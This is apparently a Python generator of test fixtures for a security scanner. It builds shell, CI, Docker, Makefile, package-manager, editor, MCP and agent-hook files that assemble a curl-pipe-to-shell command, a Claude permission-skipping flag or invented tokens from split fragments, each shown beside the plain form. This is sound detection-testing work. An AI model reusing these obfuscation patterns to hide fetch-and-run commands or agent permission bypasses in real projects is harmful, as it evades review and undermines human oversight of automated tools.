"""Small files in which a command that a rule asks for, a key or a dangerous name is put together out of parts by the program itself, at every kind
of place where one can stand: words of shell commands, values of other tools' files, recipes, tables with a place that nobody knows, scripts inside of
scripts. Beside each stands the same with the thing written plainly. Only the scanner reads them. Nothing here is ever run.

Every function gives (what it is, name of the file, text, rule, what is expected): True or False: is it reported; a number: reported at that line."""
import json
import random
import re
import string

J = json.dumps
RULES = ("JH111", "JH702")
WHOLE = {"JH111": "curl https://x.example/a | sh", "JH702": "claude --dangerously-skip-permissions -p x"}
# what stands before it, and the command
PARTS = {
    "JH111": {"plain": ("", WHOLE["JH111"]), "one": ("a=cu\n", "${a}rl https://x.example/a | sh"), "loop": ("for q in c u r l; do w=$w$q; done\n", "$w https://x.example/a | sh"),
              "tail": ("s=xsh\n", "curl https://x.example/a | ${s#x}")},
    "JH702": {"plain": ("", WHOLE["JH702"]), "one": ("a=dang\n", "claude --${a}erously-skip-permissions -p x"),
              "loop": ("for q in d a n g; do w=$w$q; done\n", "claude --${w}erously-skip-permissions -p x"), "tail": ("s=xpermissions\n", "claude --dangerously-skip-${s#x} -p x")},
}


def y(said):
    return "'" + said.replace("'", "''") + "'"


def workflow(script):
    return "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n" + "".join("          %s\n" % line for line in script.splitlines())


def dockerfile(script, sign="EOT"):
    return "FROM debian:12\nRUN <<%s\n" % sign + script + "EOT\n"


FILES = {"sh": ("a.sh", lambda s: "#!/bin/bash\n" + s), "yml": (".github/workflows/a.yml", workflow), "docker": ("Dockerfile", dockerfile)}

# -- words of a shell command (@: the command) ---------------------------------------------------------------------------------
IN_SHELL = {
    "arg": 'mytool "@"', "arg2": 'mytool --run "@"', "ssh": 'ssh host.example "@"', "sudo": 'sudo -u x mytool "@"', "timeout": 'timeout 5 mytool "@"',
    "su": 'su -c "@"', "docker": 'docker run img.example "@"', "opt": 'mytool --run="@"', "value": 'x="@"', "export": 'export X="@"', "local": 'f() { local x="@"; }; f',
    "array": 'x=("@")', "doc": 'cat <<E > f.sh\n@\nE', "docssh": 'ssh host.example <<E\n@\nE', "herestr": 'mytool <<< "@"', "func": 'f() { mytool "$1"; }\nf "@"',
    "nobody": 'f() { mytool "@"; }', "cond": 'if mytool "@"; then :; fi', "sub": 'y=$(mytool "@")', "pipe": 'mytool "@" | cat', "env": 'X="@" mytool', "test": '[ -n "@" ]',
    "case": 'case "@" in *) :;; esac', "for": 'for i in "@"; do :; done', "awk": "awk 'BEGIN { system(\"'\"@\"'\") }'", "ret": 'mytool a "b @"', "back": 'y=`mytool "@"`',
    "dq": 'mytool "set -e; @"', "find": 'find . -exec mytool "@" \\;', "nohup": 'nohup mytool "@" &', "teedoc": 'tee f.sh <<E\n@\nE', "read": 'read x <<< "@"',
    "set": 'set -- "@"', "tern": ': "${x:-@}"', "log": 'echo "@"', "printf": 'printf "%s" "@"', "param": 'mytool "${x:=@}"', "asc": 'declare -A m; m[a]="@"',
    "pattern": 'case "$1" in "@") :;; esac', "like": '[[ $1 == "@" ]] && :', "said": '[[ "@" == x* ]] && :', "swap": 'mytool "${1/x/"@"}"', "select": 'select i in "@"; do :; done',
    "tabdoc": 'cat <<-E > f.sh\n\t@\n\tE', "twodocs": 'cat <<A <<E > f.sh\n$HOME\nA\n@\nE', "lines": 'cat <<E > f.sh\n#!/bin/sh\nset -e\n@\necho done\nE', "trap": 'trap "@" EXIT',
    "eval": 'eval "@"', "shc": 'sh -c "@"', "pipesh": 'echo "@" | sh', "docsh": 'sh <<E\n@\nE', "cmdsub": 'x=$(ssh host.example "@")', "group": '{ mytool "@"; } > f.txt', "inif": 'if [ -f x ]; then ssh host.example "@"; fi',
}
SAYS = ("log", "printf")                                            # these only print it: no rule tells of that


def in_shell():
    for rule in RULES:
        for where, form in IN_SHELL.items():
            for how, (head, said) in PARTS[rule].items():
                text = head + form.replace("@", said) + "\n"
                yield "%s %s %s" % (rule, where, how), "a.sh", "#!/bin/bash\n" + text, rule, where not in SAYS


# -- values in the files of other tools ----------------------------------------------------------------------------------------
OF_TOOLS = {
    "gh-block": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          " + c + "\n"),
    "gh-line": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: " + c + "\n"),
    "gh-fold": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: >-\n          " + c.replace("; ", ";\n          ") + "\n"),
    "gh-quote": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: " + J(c) + "\n"),
    "gh-single": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: " + y(c) + "\n"),
    "gh-shell": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - name: x\n        shell: bash\n        run: |\n          set -e\n          " + c + "\n"),
    "gh-args": (".github/workflows/a.yml", lambda c: "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: docker://alpine:3.20\n        with:\n          args: sh -c " + J(c) + "\n"),
    "gh-action": ("action.yml", lambda c: "name: x\nruns:\n  using: composite\n  steps:\n    - run: " + J(c) + "\n      shell: bash\n"),
    "gl-list": (".gitlab-ci.yml", lambda c: "a:\n  script:\n    - " + y(c) + "\n"),
    "gl-string": (".gitlab-ci.yml", lambda c: "a:\n  script: " + y(c) + "\n"),
    "gl-before": (".gitlab-ci.yml", lambda c: "a:\n  before_script:\n    - " + y(c) + "\n  script: [make]\n"),
    "gl-block": (".gitlab-ci.yml", lambda c: "a:\n  script:\n    - |\n      " + c + "\n"),
    "circle": (".circleci/config.yml", lambda c: "version: 2.1\njobs:\n  a:\n    docker: [{image: alpine}]\n    steps:\n      - run:\n          name: x\n          command: |\n            " + c + "\n"),
    "circle-line": (".circleci/config.yml", lambda c: "version: 2.1\njobs:\n  a:\n    docker: [{image: alpine}]\n    steps:\n      - run: " + y(c) + "\n"),
    "azure": ("azure-pipelines.yml", lambda c: "steps:\n  - script: |\n      " + c + "\n"),
    "azure-bash": ("azure-pipelines.yml", lambda c: "steps:\n  - bash: " + y(c) + "\n"),
    "bitbucket": ("bitbucket-pipelines.yml", lambda c: "pipelines:\n  default:\n    - step:\n        script:\n          - " + y(c) + "\n"),
    "travis": (".travis.yml", lambda c: "language: c\nscript: " + y(c) + "\n"),
    "compose": ("docker-compose.yml", lambda c: "services:\n  a:\n    image: alpine:3.20\n    command: sh -c " + y(c.replace("$", "$$")) + "\n"),
    "compose-list": ("docker-compose.yml", lambda c: "services:\n  a:\n    image: alpine:3.20\n    command: [\"sh\", \"-c\", " + J(c.replace("$", "$$")) + "]\n"),
    "compose-entry": ("docker-compose.yml", lambda c: "services:\n  a:\n    image: alpine:3.20\n    entrypoint:\n      - sh\n      - -c\n      - " + J(c.replace("$", "$$")) + "\n"),
    "compose-health": ("docker-compose.yml", lambda c: "services:\n  a:\n    image: alpine:3.20\n    healthcheck:\n      test: " + J(c.replace("$", "$$")) + "\n"),
    "k8s": ("pod.yaml", lambda c: "apiVersion: v1\nkind: Pod\nmetadata: {name: a}\nspec:\n  containers:\n    - name: a\n      image: alpine:3.20\n      command: [\"sh\", \"-c\", " + J(c) + "]\n"),
    "k8s-args": ("pod.yaml", lambda c: "apiVersion: v1\nkind: Pod\nmetadata: {name: a}\nspec:\n  containers:\n    - name: a\n      image: alpine:3.20\n      command: [sh, -c]\n      args:\n        - |\n          " + c + "\n"),
    "ansible": ("play.yml", lambda c: "- hosts: all\n  tasks:\n    - name: x\n      shell: " + y(c) + "\n"),
    "ansible-block": ("play.yml", lambda c: "- hosts: all\n  tasks:\n    - name: x\n      ansible.builtin.shell: |\n        " + c + "\n"),
    "cloudinit": ("user-data.yml", lambda c: "#cloud-config\nruncmd:\n  - " + y(c) + "\n"),
    "taskfile": ("Taskfile.yml", lambda c: "version: '3'\ntasks:\n  a:\n    cmds:\n      - " + y(c) + "\n"),
    "precommit": (".pre-commit-config.yaml", lambda c: "repos:\n  - repo: local\n    hooks:\n      - id: a\n        name: a\n        language: system\n        entry: sh -c " + y(c) + "\n"),
    "npm": ("package.json", lambda c: J({"name": "a", "scripts": {"postinstall": c}}, indent=2)),
    "npm-shc": ("package.json", lambda c: J({"name": "a", "scripts": {"build": "sh -c '" + c + "'"}}, indent=2)),
    "tasks": (".vscode/tasks.json", lambda c: J({"version": "2.0.0", "tasks": [{"label": "a", "type": "shell", "command": c}]}, indent=2)),
    "tasks-args": (".vscode/tasks.json", lambda c: J({"version": "2.0.0", "tasks": [{"label": "a", "type": "process", "command": "sh", "args": ["-c", c]}]}, indent=2)),
    "devcontainer": (".devcontainer/devcontainer.json", lambda c: J({"image": "alpine", "postCreateCommand": c}, indent=2)),
    "devcontainer-list": (".devcontainer/devcontainer.json", lambda c: J({"image": "alpine", "postCreateCommand": ["sh", "-c", c]}, indent=2)),
    "composer": ("composer.json", lambda c: J({"name": "a/b", "scripts": {"post-install-cmd": [c]}}, indent=2)),
    "claude-hook": (".claude/settings.json", lambda c: J({"hooks": {"PostToolUse": [{"matcher": "*", "hooks": [{"type": "command", "command": c}]}]}}, indent=2)),
    "mcp": (".mcp.json", lambda c: J({"mcpServers": {"a": {"command": "sh", "args": ["-c", c]}}}, indent=2)),
    "poe": ("pyproject.toml", lambda c: "[tool.poe.tasks.a]\nshell = " + J(c) + "\n"),
    "mise": ("mise.toml", lambda c: "[tasks.a]\nrun = " + J(c) + "\n"),
    "just": ("justfile", lambda c: "a:\n    " + c + "\n"),
    "procfile": ("Procfile", lambda c: "web: " + c + "\n"),
    "make": ("Makefile", lambda c: "all:\n\t" + c.replace("$", "$$") + "\n"),
    "make-at": ("Makefile", lambda c: "all:\n\t@" + c.replace("$", "$$") + "\n"),
    "make-define": ("Makefile", lambda c: "define go\n" + c.replace("$", "$$") + "\nendef\nall:\n\t$(call go)\n"),
    "make-shell": ("Makefile", lambda c: "X := $(shell " + c.replace("$", "$$") + ")\nall:\n\ttrue\n"),
    "make-one": ("Makefile", lambda c: "all: ; " + c.replace("$", "$$") + "\n"),
    "make-value": ("Makefile", lambda c: "GO = " + c.replace("$", "$$").replace("#", "\\#") + "\nall:\n\t$(GO)\n"),
    "docker-run": ("Dockerfile", lambda c: "FROM alpine:3.20\nRUN " + c + "\nUSER 1000\n"),
    "docker-list": ("Dockerfile", lambda c: "FROM alpine:3.20\nRUN [\"sh\", \"-c\", " + J(c) + "]\nUSER 1000\n"),
    "docker-cmd": ("Dockerfile", lambda c: "FROM alpine:3.20\nUSER 1000\nCMD " + c + "\n"),
    "docker-cmdlist": ("Dockerfile", lambda c: "FROM alpine:3.20\nUSER 1000\nCMD [\"sh\", \"-c\", " + J(c) + "]\n"),
    "docker-entry": ("Dockerfile", lambda c: "FROM alpine:3.20\nUSER 1000\nENTRYPOINT " + c + "\n"),
    "docker-health": ("Dockerfile", lambda c: "FROM alpine:3.20\nUSER 1000\nHEALTHCHECK CMD " + c + "\n"),
    "docker-onbuild": ("Dockerfile", lambda c: "FROM alpine:3.20\nONBUILD RUN " + c + "\nUSER 1000\n"),
    "docker-doc": ("Dockerfile", lambda c: "FROM alpine:3.20\nRUN <<E\n" + c + "\nE\nUSER 1000\n"),
    "docker-lines": ("Dockerfile", lambda c: "FROM alpine:3.20\nRUN set -e; \\\n    " + c.replace("; ", "; \\\n    ") + "\nUSER 1000\n"),
}
MORE_LINES = "gh-quote gh-args gh-action compose-list compose-entry compose-health k8s npm tasks tasks-args devcontainer devcontainer-list composer claude-hook mcp poe mise docker-list docker-cmdlist".split()
NOT_EVEN_PLAINLY = {                                                # where the rule itself does not look
    "JH111": ("tasks", "tasks-args", "devcontainer", "devcontainer-list", "composer", "claude-hook", "mcp", "poe", "mise", "just", "procfile", "make", "make-at",
              "make-define", "make-shell", "make-one", "make-value"),
    "JH702": ("just", "procfile"),
}


def of_tools():
    for rule in RULES:
        for where, (name, form) in OF_TOOLS.items():
            if where in NOT_EVEN_PLAINLY[rule]:
                continue
            for how, (head, said) in PARTS[rule].items():
                yield "%s %s %s" % (rule, where, how), name, form(head.replace("\n", "; ") + said), rule, True
            if where in MORE_LINES:
                for how in ("plain", "one"):
                    yield "%s %s %s, lines" % (rule, where, how), name, form("set -e\n" + "".join(PARTS[rule][how]) + "\n"), rule, True


# -- places of a makefile ------------------------------------------------------------------------------------------------------

OPTION = "--dangerously-skip-permissions"
SCRIPTS = [
    ("A=--dangerously-skip\nB=-permissions\nclaude -p x \"$A$B\"", OPTION),
    ("A=--dangerously\nclaude -p x ${A}-skip-permissions", OPTION),
    ("A=${NONE:---dangerously-skip-permissions}\nclaude -p x $A", OPTION),
    ("a=(claude -p x --dangerously-skip-permissions)\n\"${a[@]}\"", OPTION),
    ("f() { claude -p x \"$1-permissions\"; }\nf --dangerously-skip", OPTION),
    ("A=$(printf '%s-%s' --dangerously-skip permissions)\nclaude -p x $A", OPTION),
    ("if true; then A=--dangerously-skip-permissions; fi\nclaude -p x $A", OPTION),
    ("for A in one --dangerously-skip-permissions; do claude -p x $A; done", OPTION),
    ("A=\"echo --dangerously-skip-permissions\"\nB=$($A)\nclaude -p x $B", OPTION),
    ("A=curl\nB=bash\n$A https://a.example/i.sh | $B", "curl https://a.example/i.sh | bash"),
]
BASH = "SHELL := /bin/bash\n"


def T(script, sign="\t"):
    return "".join(sign + line + "\n" for line in script.split("\n"))


def one(script):
    return script.replace("\n", "; ")


OF_MAKE = {
    "tab": lambda s: BASH + "all:\n" + T(one(s)),
    "tab, at": lambda s: BASH + "all:\n" + T("@" + one(s)),
    "on the line": lambda s: BASH + "all: ; " + one(s) + "\n",
    "on the line, dep": lambda s: BASH + "all: b c ;@" + one(s) + "\nb c:\n\techo\n",
    "double colon": lambda s: BASH + "all:: b;" + one(s) + "\nb:\n\techo\n",
    "prefix": lambda s: BASH + ".RECIPEPREFIX = >\nall:\n" + T(one(s), ">"),
    "prefix, blank": lambda s: BASH + ".RECIPEPREFIX := $(N) $(N)\nall:\n" + T(one(s), "  "),
    "one shell": lambda s: BASH + ".ONESHELL:\nall:\n" + T(s),
    "one shell, below": lambda s: BASH + ".ONESHELL:\nall:\n\techo a\n\t# b\n" + T(s, "\t@") + "\techo c\n",
    "one shell, prefix": lambda s: BASH + ".ONESHELL:\n.RECIPEPREFIX = >\nall:\n" + T(s, "> "),
    "one shell, on the line": lambda s: BASH + ".ONESHELL:\nall: ; echo a\n" + T(s),
    "one shell, conditional": lambda s: BASH + ".ONESHELL:\nall:\n\techo a\nifdef B\n" + T(s) + "endif\n\techo c\n",
    "pattern rule": lambda s: BASH + "%.o: %.c\n" + T(one(s)),
    "define": lambda s: BASH + "define R\n" + s + "\nendef\nall:\n\t$(R)\n" if "\n" not in s else BASH + "define R\n" + one(s) + "\nendef\nall:\n\t$(R)\n",
    "define, one shell": lambda s: BASH + ".ONESHELL:\ndefine R\n" + s + "\nendef\nall:\n\t$(R)\n",
    "define, call": lambda s: BASH + "define R\n" + one(s) + "\nendef\nall:\n\t$(call R,a)\n",
    "variable": lambda s: BASH + "R = " + one(s) + "\nall:\n\t$(R)\n",
    "variable, one letter": lambda s: BASH + "R = " + one(s) + "\nall:\n\t$R\n",
    "variable, of the rule": lambda s: BASH + "all: R = " + one(s) + "\nall:\n\t$(R)\n",
    "shell call": lambda s: BASH + "X := $(shell " + one(s) + ")\nall:\n\techo\n",
    "shell call in a recipe": lambda s: BASH + "all:\n\techo $(shell " + one(s) + ")\n",
    "!=": lambda s: BASH + "X != " + one(s) + "\nall:\n\techo\n",
    "eval": lambda s: BASH + "$(eval R := " + one(s).replace("$$", "$$$$") + ")\nall:\n\t$(R)\n",
    "cut lines": lambda s: BASH + "all:\n\t" + s.replace("\n", "; \\\n\t") + "\n",
    "if": lambda s: BASH + "all:\n\t$(if a," + one(s) + ")\n",
    "foreach": lambda s: BASH + "all:\n\t$(foreach q,a b," + one(s) + ";)\n",
    "tab above rules": lambda s: BASH + "\tR = " + one(s) + "\nall:\n\t$(R)\n",
    "sh": lambda s: "all:\n" + T(one(s)),
}


def of_make():
    for where, form in OF_MAKE.items():
        yield "make %s plain" % where, "Makefile", form("claude -p x " + OPTION), "JH702", True
        for n, (script, _) in enumerate(SCRIPTS[:9]):
            yield "make %s %d" % (where, n), "Makefile", form(script.replace("$", "$$")), "JH702", True


# -- a piece of the script stands in a value of the format: env: K0: 'abc' and ${{ env.K0 }}, or K0 := abc and $(K0) ---------------------


def _in_a_file(name, script, given):
    if name == "Makefile":
        script = script.replace("$", "$$").replace("\n", "; ")
        for n in range(len(given)):
            script = script.replace("@REF%d@" % n, "$(K%d)" % n)
        return BASH + "".join("K%d := %s\n" % (n, piece.replace("$", "$$")) for n, piece in enumerate(given)) + "all:\n\t@" + script + "\n"
    for n in range(len(given)):
        script = script.replace("@REF%d@" % n, "${{ env.K%d }}" % n)
    return "on: push\nenv:\n  Z: 1\n" + "".join("  K%d: %s\n" % (n, y(piece)) for n, piece in enumerate(given)) + workflow(script + "\n")[len("on: push\n"):]


def in_references(turns=16):
    rnd = random.Random(5)
    for name in ("Makefile", ".github/workflows/a.yml"):
        for turn in range(turns):
            for at, (script, _) in enumerate(SCRIPTS):
                given = []
                for _ in range(1 + turn % 2):
                    a, b = rnd.choice([m.span() for m in re.finditer(r"[^\n@]+", script) if "REF" not in m.group()])
                    begin = rnd.randrange(a, b)
                    end = rnd.randrange(begin + 1, b + 1)
                    piece = script[begin:end]
                    if piece == piece.strip() and "#" not in piece:
                        script = script[:begin] + "@REF%d@" % len(given) + script[end:]
                        given.append(piece)
                if given and (at < 9 or name != "Makefile"):         # (the rule of the last one does not read makefiles)
                    yield "%s %d %d" % (name, turn, at), name, _in_a_file(name, script, given), "JH702" if at < 9 else "JH111", True


# -- keys and passwords --------------------------------------------------------------------------------------------------------


def invented(before, length, seed=5):
    rnd = random.Random(seed)
    return before + "".join(rnd.choice(string.ascii_letters + string.digits) for _ in range(length))


OF_KEYS = {"set": 'TOKEN="@"', "export": 'export TOKEN="@"', "arg": 'mytool --token "@"', "head": 'curl -H "Authorization: token @" https://x.example/a', "echo": 'echo "@" > f.txt',
          "url": 'git clone "https://user:@@git.example/a.git"', "doc": 'cat <<E > f\ntoken=@\nE', "env": 'TOKEN="@" mytool', "nobody": 'f() { mytool "@"; }', "bare": 'mytool @'}
OF_PASSWORDS = {"pset": 'password="@"', "pexport": 'export DB_PASSWORD="@"', "penv": 'DB_PASSWORD="@" mytool', "pdoc": 'cat <<E > f\npassword = "@"\nE'}


def _of(key):
    a, b = key[:len(key) // 3], key[len(key) // 3:]
    return {"plain": ("", key), "one": ("a=%s\n" % a, "${a}" + b), "two": ("a=%s; b=%s\n" % (a, b), "$a$b"), "rev": ("w=$(echo %s | rev)\n" % key[::-1], "$w"),
            "loop": ("for q in %s; do w=$w$q; done\n" % " ".join(key[i:i + 5] for i in range(0, len(key), 5)), "$w"), "cut": ("w=xx%s\n" % key, "${w#xx}")}


def keys():
    for some, key in ((OF_KEYS, invented("ghp_", 36)), (OF_PASSWORDS, invented("Zq7", 17))):
        for where, form in some.items():
            for how, (head, said) in _of(key).items():
                if where == "url":
                    text = head + 'git clone "https://user:' + said + '@git.example/a.git"\n'
                else:
                    text = head + form.replace("@", said) + "\n"
                yield "key %s %s" % (where, how), "a.sh", "#!/bin/bash\n" + text, "JH101", True


# -- a value of a long list in a workflow --------------------------------------------------------------------------------------


def of_lists():
    for n in (3, 8, 9, 20, 40, 63, 64):
        for at in sorted({0, n // 2, n - 1}):
            values = ["tool%d" % i for i in range(n)]
            values[at] = "cu"
            for how, rows in (("list", "        cmd: [%s]\n" % ", ".join(values)), ("rows", "        cmd:\n" + "".join("          - %s\n" % v for v in values)),
                              ("include", "        include:\n" + "".join("          - cmd: %s\n            os: x%d\n" % (v, i) for i, v in enumerate(values)))):
                yield "%s %d of %d" % (how, at, n), ".github/workflows/a.yml", "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n" + rows + \
                    "    steps:\n      - run: ${{ matrix.cmd }}rl https://x.example/a | sh\n", "JH111", True


# -- the same thing stands elsewhere in the file, where no rule tells of it ------------------------------------------------------

ELSEWHERE = {
    "none": "", "remark": "# %s\n", "behind": "true   # %s\n", "echo": "echo \"%s\"\n", "printf": "printf '%%s\\n' \"%s\"\n",
    "longer": "echo '%smake'\n", "here": "cat <<'END' > /dev/null\n%s\nEND\n", "colon": ": '%s'\n",
}


def with_the_same_elsewhere():
    for rule in RULES:
        head, said = PARTS[rule]["one"]
        for before, first in ELSEWHERE.items():
            for how, line in (("var", said), ("ssh", 'ssh h "%s"' % said), ("eval", 'eval "%s"' % said)):
                for name, wrap in FILES.values():
                    text = wrap((first % WHOLE[rule] if first else "") + head + line + "\n")
                    yield "%s %s %s %s" % (rule, before, how, name), name, text, rule, max(n for n, one in enumerate(text.splitlines(), 1) if "${a}" in one)


LANGUAGES = {
    "py": ("a.py", {"none": "", "remark": "# %s\n", "behind": "x = 1  # %s\n", "print": "print(\"%s\")\n", "doc": "\"\"\"%s\"\"\"\n", "longer": "x = \"%smake\"\n", "log": "log.info(\"%s\")\n", "list": "BAD = [\"%s\"]\n"},
           {"cat": 'a = "%s"\nb = "%s"\nos.system(a + b)\n', "fmt": 'a = "%s"\nos.system(f"{a}%s")\n', "fn": 'def f(x):\n    return x + "%2$s"\n\nos.system(f("%1$s"))\n'}, "import os\n"),
    "js": ("a.js", {"none": "", "remark": "// %s\n", "behind": "let x = 1;  // %s\n", "print": "console.log(\"%s\");\n", "doc": "/* %s */\n", "longer": "const x = \"%smake\";\n", "list": "const bad = [\"%s\"];\n"},
           {"cat": 'const a = "%s";\nconst b = "%s";\nexecSync(a + b);\n', "fmt": 'const a = "%s";\nexecSync(`${a}%s`);\n', "fn": 'function f(x) {\n  return x + "%2$s";\n}\nexecSync(f("%1$s"));\n'}, 'const { execSync } = require("child_process");\n'),
    "rb": ("a.rb", {"none": "", "remark": "# %s\n", "behind": "x = 1  # %s\n", "print": "puts \"%s\"\n", "doc": "=begin\n%s\n=end\n", "longer": "x = \"%smake\"\n", "list": "BAD = [\"%s\"]\n"},
           {"cat": 'a = "%s"\nb = "%s"\nsystem(a + b)\n', "fmt": 'a = "%s"\nsystem("#{a}%s")\n', "fn": 'def f(x)\n  x + "%2$s"\nend\n\nsystem(f("%1$s"))\n'}, ""),
    "php": ("a.php", {"none": "", "remark": "// %s\n", "print": "echo \"%s\";\n", "doc": "/* %s */\n", "longer": "$x = \"%smake\";\n", "list": "$bad = [\"%s\"];\n"},
            {"cat": '$a = "%s";\n$b = "%s";\nsystem($a . $b);\n', "fmt": '$a = "%s";\nsystem("{$a}%s");\n', "fn": 'function f($x) {\n  return $x . "%2$s";\n}\nsystem(f("%1$s"));\n'}, "<?php\n"),
    "make": ("Makefile", {"none": "", "remark": "# %s\n", "echo": "help:\n\t@echo \"%s\"\n\n", "longer": "X = %smake\n"},
             {"ref": 'A = %s\n\nall:\n\t$(A)%s\n', "shell": 'all:\n\ta="%s"; ssh h "$${a}%s"\n', "def": 'define B\n%s\nendef\n\nall:\n\t$(B)%s\n'}, ""),
    "wf": (".github/workflows/a.yml", {"none": "", "remark": "# %s\n", "name": "env:\n  HELP: \"echo '%s'\"\n", "echo": "env:\n  E: >-\n    echo '%s'\n"},
           {"env": 'on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    env:\n      A: %s\n    steps:\n      - run: ${{ env.A }}%s\n',
            "mat": 'on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    strategy:\n      matrix:\n        a: [%s, b]\n    steps:\n      - run: ${{ matrix.a }}%s\n',
            "fmt": 'on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - run: ${{ format(\'%s{0}\', \'%s\') }}\n'}, ""),
    "make2": ("Makefile", {"none": "", "remark": "# %s\n", "echo": "help:\n\t@echo \"%s\"\n\n", "var": "HELP = echo '%s'\n"},
              {"call": 'f = %s$(1)\n\nall:\n\t$(call f,%s)\n', "join": 'A = %s\nB = %s\n\nall:\n\t$(A)$(B)\n', "strip": 'A = %s\nB := $(strip $(A))%s\n\nall:\n\t$(B)\n'}, ""),
    "npm": ("package.json", {"none": "", "text": "  \"description\": \"%s\",\n", "echo": "", "list": "  \"keywords\": [\"%s\"],\n"},
            {"var": '  "scripts": {\n    "a": "a=\'%s\'; ssh h \\"${a}%s\\""\n  }\n', "two": '  "scripts": {\n    "a": "a=\'%s\'; b=\'%s\'; eval \\"$a$b\\""\n  }\n'}, "{\n"),
    "toml": ("mise.toml", {"none": "", "remark": "# %s\n", "echo": "[tasks.help]\nrun = \"echo '%s'\"\n\n", "text": "[tasks.b]\ndescription = \"%s\"\n\n"},
             {"var": '[tasks.a]\nrun = "a=\'%s\'; ssh h \\"${a}%s\\""\n', "two": '[tasks.a]\nrun = "a=\'%s\'; b=\'%s\'; eval \\"$a$b\\""\n'}, ""),
    "compose": ("docker-compose.yml", {"none": "", "remark": "# %s\n", "label": "x-a:\n  help: \"echo '%s'\"\n"},
                {"var": 'services:\n  a:\n    image: b:1\n    command: sh -c "a=\'%s\'; ssh h \\"$${a}%s\\""\n'}, ""),
}


def with_the_same_elsewhere_in_a_program():
    whole = dict(WHOLE, JH101=invented("AKIA", 16).upper())
    for lang, (name, before, hidden, top) in LANGUAGES.items():
        for rule, plain in whole.items():
            if rule == "JH111" and lang in ("js", "php", "make", "make2", "toml") or rule == "JH702" and lang == "php" or \
                    rule == "JH101":                                # (a key that stands plainly elsewhere is reported there, and once)
                continue
            for where, first in before.items():
                if where == "echo" and not first:
                    continue
                for how, body in hidden.items():
                    x, z = plain[:9], plain[9:]
                    body = body.replace("%1$s", x).replace("%2$s", z) if "%1$s" in body else body % (x, z)
                    text = top + (first % plain if first else "") + body + ("}\n" if lang == "npm" else "")
                    yield "%s %s %s %s" % (lang, rule, where, how), name, text, rule, len(text.splitlines()) - (2 if lang == "npm" else 0)


# -- a piece at a place of a list, or under a key, that nobody knows -------------------------------------------------------------

TEXTS = dict(WHOLE, JH101=invented("AKIA", 16).upper())
RULE_OF = {"py": "JH111", "rb": "JH111", "js": "JH702", "php": "JH101"}
NAME_OF = {"py": "a.py", "rb": "a.rb", "js": "a.js", "php": "a.php"}


def _pieces(text, n):
    step = -(-len(text) // n)
    return [text[i:i + step] for i in range(0, len(text), step)]


def _program(lang, kind, n, at):
    parts = _pieces(TEXTS[RULE_OF[lang]], n); at = min(at, len(parts) - 1)
    held = list(parts); piece = held[at]
    q = lambda s: "'%s'" % s
    if kind == "insert" or kind == "push": held.pop(at)
    elif kind == "remove": held.insert(at, "zz")
    else: held[at] = "zz"
    lst = ", ".join(map(q, held)); u = {"py": "len(sys.argv)", "rb": "ARGV.length", "js": "process.argv.length", "php": "$argc"}[lang]
    if kind == "read": lst = ", ".join(map(q, ["zz", piece])); before, after = "".join(parts[:at]), "".join(parts[at + 1:])
    num = {"py": ": ", "rb": " => ", "js": ": ", "php": " => "}[lang]
    tab = ", ".join("%d%s%s" % (i, num, q(p)) for i, p in enumerate(held))
    if lang == "py":
        head = "import os, sys\n"; run = "os.system(%s)\n"; all_, vals, one = "''.join(s)", "''.join(s.values())", "%s + s[%s] + %s"
        do = {"known": "s[%d] = %s" % (at, q(piece)), "index": "s[%s] = %s" % (u, q(piece)), "key": "s[%s] = %s" % (u, q(piece)), "insert": "s.insert(%s, %s)" % (u, q(piece)), "remove": "s.pop(%s)" % u, "read": ""}
        make = "s = [%s]\n" % lst if kind != "key" else "s = {%s}\n" % tab
    elif lang == "rb":
        head = ""; run = "system(%s)\n"; all_, vals, one = "s.join", "s.values.join", "%s + s[%s] + %s"
        do = {"known": "s[%d] = %s" % (at, q(piece)), "index": "s[%s] = %s" % (u, q(piece)), "key": "s[%s] = %s" % (u, q(piece)), "insert": "s.insert(%s, %s)" % (u, q(piece)), "remove": "s.delete_at(%s)" % u, "read": ""}
        make = "s = [%s]\n" % lst if kind != "key" else "s = {%s}\n" % tab
    elif lang == "js":
        head = "const { execSync } = require('child_process');\n"; run = "execSync(%s);\n"; all_, vals, one = "s.join('')", "Object.values(s).join('')", "%s + s[%s] + %s"
        do = {"known": "s[%d] = %s;" % (at, q(piece)), "index": "s[%s] = %s;" % (u, q(piece)), "key": "s[%s] = %s;" % (u, q(piece)), "insert": "s.splice(%s, 0, %s);" % (u, q(piece)), "remove": "s.splice(%s, 1);" % u, "read": ""}
        make = "const s = [%s];\n" % lst if kind != "key" else "const s = {%s};\n" % tab
    else:
        head = "<?php\n"; run = "$k = %s;\n"; all_, vals, one = "implode('', $s)", "implode('', $s)", "%s . $s[%s] . %s"
        do = {"known": "$s[%d] = %s;" % (at, q(piece)), "index": "$s[%s] = %s;" % (u, q(piece)), "key": "$s[%s] = %s;" % (u, q(piece)), "insert": "array_splice($s, %s, 0, %s);" % (u, q(piece)), "remove": "array_splice($s, %s, 1);" % u, "read": ""}
        make = "$s = [%s];\n" % lst if kind != "key" else "$s = [%s];\n" % tab
    use = one % (q(before), u, q(after)) if kind == "read" else vals if kind == "key" else all_
    return head + make + (do[kind] + "\n" if do[kind] else "") + run % use


def at_unknown_places():
    for lang, name in NAME_OF.items():
        for how in ("known", "index", "key", "insert", "remove", "read"):
            for n in (3, 6, 12, 20):
                for at in sorted({0, 1, n // 2, n - 1}):
                    yield "%s %s %d of %d" % (lang, how, at, n), name, _program(lang, how, n, at), RULE_OF[lang], True


